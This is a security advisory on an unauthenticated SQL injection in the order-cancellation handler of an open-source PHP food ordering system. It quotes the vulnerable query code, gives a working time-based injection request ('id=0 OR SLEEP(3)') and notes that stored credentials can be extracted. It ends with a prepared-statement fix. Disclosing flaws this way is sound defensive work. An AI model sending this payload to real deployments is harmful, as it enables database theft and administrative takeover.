# SQL Injection in Food Ordering System — `routers/cancel-order.php`

| Field | Value |
|---|---|
| Product | Food Ordering System |
| Vendor | https://github.com/haxxorsid/food-ordering-system |
| Affected version | 1.0 (all commits; latest `master`) |
| Fixed in | Unfixed (project unmaintained) |
| Component | Order cancellation handler |
| File | `routers/cancel-order.php` |
| Parameter | `id` (POST) |
| Vulnerability | SQL Injection (unauthenticated) |
| CWE | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| CVSS 3.1 | 8.6 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L` |
| CVE ID | Pending |
| Researcher | macoy |

## Summary

The `routers/cancel-order.php` request handler of Food Ordering System concatenates the `id` POST
parameter directly into a SQL statement without any sanitization or prepared statement. The
handler performs no authentication check (`includes/connect.php` only opens the database
connection), so a remote, unauthenticated attacker can inject arbitrary SQL.

## Technical details

```php
$status = $_POST['status'];
$id = $_POST['id'];
$sql = "UPDATE orders SET status='$status', deleted=1 WHERE id=$id;";
$con->query($sql);
$sql = mysqli_query($con, "SELECT * FROM orders where id=$id");
```

The `id` value reaches the query unescaped and in a numeric context, allowing boolean-
and time-based blind SQL injection.

## Proof of concept

Confirmed on a clean install (time-based). No authentication required:

```http
POST /routers/cancel-order.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

id=0 OR SLEEP(3)&status=x
```

The response is delayed by ~36 s (baseline ~0.03 s), confirming the injection. The
resulting statement is:

```sql
UPDATE orders SET status='x', deleted=1 WHERE id=0 OR SLEEP(3);
```

The same entry point allows boolean/time-based extraction of arbitrary database contents,
including the clear-text credentials stored in the `users` table.

## Impact

A remote, unauthenticated attacker can read arbitrary data from the application database
(blind SQL injection) and, because the endpoint itself performs a privileged state change
with no authentication, can additionally abuse it directly. Combined with the clear-text
password storage, full administrative compromise is achievable.

## Remediation

Use a parameterized query (prepared statement) and enforce authentication/authorization on
the handler:

```php
$stmt = $con->prepare("/* ... */ WHERE id = ?");
$stmt->bind_param("i", $_POST['id']);
$stmt->execute();
```

## References

- https://github.com/haxxorsid/food-ordering-system
- https://cwe.mitre.org/data/definitions/89.html

## Credit

Discovered by **macoy**.
